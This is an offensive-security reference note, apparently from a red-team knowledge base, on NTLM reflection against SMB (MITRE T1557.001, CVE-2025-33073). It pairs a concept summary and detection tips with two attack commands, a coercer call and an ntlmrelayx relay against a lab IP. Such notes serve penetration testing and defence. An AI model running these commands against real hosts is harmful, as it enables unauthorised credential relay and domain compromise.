---
note_id: AD-2-01
title: "NTLM reflection"
type: technique
phase: initial
mitre: [T1557.001]
impact_tier: standard
state_modifying: false
tools: [impacket, petitpotam]
canvas_node_id: 0df0e5a98b06
tags: [active-directory, technique, phase/initial, mitre/T1557.001]
---

# NTLM reflection

**MITRE:** `T1557.001`  |  **Phase:** `initial`  |  **Tools:** `impacket`, `petitpotam`
> **Detection:** Correlate SMB access-control, network-logon, share/endpoint authorization and patch telemetry; do not use loopback or relay patterns as CVE proof.

---

### Affected object / attribute
**SMB authentication** on the target host.

### Concept (deep)
Reflect an authentication attempt **back to the same host/service** it originated from, gaining the victim’s own privileges without possessing the credential. Requires a coercion loop and a service that accepts its own auth (no signing/EPA). Underpins **CVE-2025-33073** chains.

### Commands
```bash
# ── Coerce + reflect ─────────────────────────────────────────────────
coercer coerce -u user -p pass -t 10.10.10.5 -l 10.10.10.99
ntlmrelayx.py -t smb://10.10.10.5 -smb2support -socks
```

### Detection
**SMB auth where client IP == server IP**; `RestrictNTLM`; SMB signing.

---

## Connections
- **Parent MOC:** [[02 - Initial Access & Foothold]]
- **Upstream / Prerequisites:** [[Coerced authentication to NTLM relay]] *(reflect SMB)*
- **Downstream / Next Steps:** [[M2 - Domain Foothold]] *(host shell)*
- **Tools Used:** [[impacket]], [[PetitPotam]]
- **Visual Map:** [[AD.canvas]]
